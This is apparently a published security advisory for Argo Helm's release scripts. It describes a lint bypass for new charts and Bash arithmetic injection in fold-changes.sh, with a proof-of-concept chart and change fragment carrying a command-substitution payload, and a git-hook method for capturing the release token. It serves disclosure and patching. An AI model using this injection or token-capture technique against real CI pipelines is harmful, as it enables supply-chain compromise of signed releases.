---
title: "Argo Helm – New-chart lint bypass and Bash arithmetic injection in fold-changes.sh"
date: 2026-12-22
publishDate: 2026-12-20
draft: false
weight: 1
project: "Argo Helm"
ghsa: "GHSA-8w7m-m6v5-8cc2"
cve: ""
severity: "High"
vector: "CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:A/VC:H/VI:N/VA:N/SC:N/SI:H/SA:N"
cvss_version: "4.0"
disclosed: "2026-12-22"
status: "Published"
affected: "argo-helm <= 10.20.12"
patched: "Fixed in commit cc4468a29"
cwe: ["CWE-20", "CWE-78", "CWE-94"]
description: "A new chart skipped change-fragment validation. After merge, Bash arithmetic evaluated attacker-controlled fragment values in the release fold job, immediately before the release App token was minted."
tags: ["Argo Helm", "CI/CD", "Command Injection", "Supply Chain"]
---

## Summary

`scripts/lint-changelog.sh` skips the entire validation loop when a pull request adds a new chart. That lets a new chart ship an arbitrary unvalidated change fragment. After merge, `scripts/fold-changes.sh` evaluates the fragment's bump value and `Chart.yaml` version in Bash arithmetic, allowing command execution in the post-merge fold job.

The fold job immediately afterwards mints the release GitHub App token with `contents: write` and main ruleset bypass permission, and the next step runs with `GH_TOKEN` set. A payload executed during folding can capture or exfiltrate that token via a git hook, `BASH_ENV`/`GITHUB_ENV`, or `GITHUB_PATH`.

## Technical details

**Repository:** `argoproj/argo-helm`
**Commit:** `498eab0e3e37afba6736095c22b7a54ba5d1609a`
**Affected component:** release automation (`scripts/lint-changelog.sh`, `scripts/fold-changes.sh`, `.github/workflows/publish.yml`)

### New-chart validation skip

`scripts/lint-changelog.sh:17-18`:

```bash
# A new chart is released at the version its Chart.yaml sets.
git diff --quiet --diff-filter=A "${base}...HEAD" -- "${dir}/Chart.yaml" || continue
```

For a newly added chart, `Chart.yaml` is an added file, `git diff --quiet --diff-filter=A` exits 1, and `|| continue` skips fragment count, YAML validity, bump/kind/description validation, and Chart.yaml checks. The script still prints `Change fragments are valid`.

That skip was added in commit `966468b9` (`fix(github): skip the change fragment lint for new charts`) but skips the entire validation block rather than only the version/changelog checks. A new chart's fragment is still consumed by `fold-changes.sh` after merge.

### Bash arithmetic evaluation

`scripts/fold-changes.sh:12-19`:

```bash
bumps=$(yq ea -N '.bump' "${fragments[@]}")
IFS=. read -r major minor patch <<< "$(yq '.version' "${chart_yaml}")"
if grep -qx major <<< "${bumps}"; then
  major=$((major + 1)); minor=0; patch=0
elif grep -qx minor <<< "${bumps}"; then
  minor=$((minor + 1)); patch=0
else
  patch=$((patch + 1))
fi
```

A new chart with `version: 1.2.0+bumps` makes `patch` equal `0+bumps`. Bash arithmetic recursively evaluates the shell variable `bumps` from the fragment. A bump value containing `0+major[$(...)]` executes the command substitution in the post-merge fold job.

### Workflow context

The fold job runs on push to `main` for `charts/**` changes (`.github/workflows/publish.yml:45-85`):

1. **Fold change fragments** runs `./scripts/fold-changes.sh`.
2. **Get release App token** creates the release GitHub App token (`contents: write`; the App is a bypass actor on main's ruleset).
3. **Push version bumps** runs with `GH_TOKEN: ${{ steps.app-token.outputs.token }}` and executes `gh api`, `git add`, `git commit`, and `git push`.

Command execution in step 1 can install `.git/hooks/pre-commit`, set `BASH_ENV` through `$GITHUB_ENV`, or prepend a malformed `gh`/`git` wrapper through `$GITHUB_PATH`. The next step then runs with the release App token and captures or exfiltrates it.

## Proof of concept

Verified locally against a copy of the repository at commit `498eab0e...` with Helm v4.2.3.

Add a new chart `charts/poc` with `Chart.yaml`:

```yaml
apiVersion: v2
description: PoC chart
name: poc
type: application
version: 1.2.0+bumps
appVersion: "1.0.0"
maintainers:
  - name: argoproj
    url: https://argoproj.github.io/
annotations:
  artifacthub.io/changes: |
    - kind: added
      description: Initial release
```

Add a change fragment `charts/poc/changes/x.yaml`:

```yaml
bump: "0+major[$(touch /tmp/opencode/fold_poc_ran; echo 0)]"
kind: added
description: Initial release
```

PR checks pass:

```bash
$ ./scripts/lint-changelog.sh 498eab0e
Change fragments are valid ✔
exit 0

$ helm dependency build charts/poc
exit 0

$ helm lint --strict charts/poc
1 chart(s) linted, 0 chart(s) failed
exit 0
```

Running the fold script executes the command substitution:

```bash
$ ./scripts/fold-changes.sh
charts/poc: 1.2.2
exit 0

$ ls -l /tmp/opencode/fold_poc_ran
-rw-r--r-- ... /tmp/opencode/fold_poc_ran
```

A hook payload was also verified. The fragment command wrote `.git/hooks/pre-commit` that records `$GH_TOKEN`. After `fold-changes.sh`, simulating the next workflow step:

```bash
$ GH_TOKEN=FAKE_RELEASE_APP_TOKEN git commit -s -m "chore(release): fold change fragments"
...
$ cat /tmp/opencode/hook_token
FAKE_RELEASE_APP_TOKEN
```

The same persistence can be achieved through `BASH_ENV` via `$GITHUB_ENV` or a wrapper prepended through `$GITHUB_PATH`, both of which execute in the subsequent **Push version bumps** step with the release App token present.

## Impact

Arbitrary code execution in the post-merge fold job, which runs in a context that immediately afterwards creates and uses the release GitHub App token (`contents: write`, bypass actor on main's ruleset).

With that token an attacker can push directly to `main` bypassing review, modify charts or release automation, alter dependency digests/workflows, and trigger signed chart releases — full release-pipeline and signed-chart compromise.

## Patches

Fixed in commit `cc4468a29`. A new chart can no longer skip the change fragment checks in `scripts/lint-changelog.sh`. `scripts/fold-changes.sh` now refuses a chart version that is not plain `MAJOR.MINOR.PATCH` before it reaches Bash arithmetic.

No chart release is required.

## References

- [GHSA-8w7m-m6v5-8cc2](https://github.com/advisories/GHSA-8w7m-m6v5-8cc2)
- Commit `498eab0e3e37afba6736095c22b7a54ba5d1609a` (reported), `cc4468a29` (fixed)
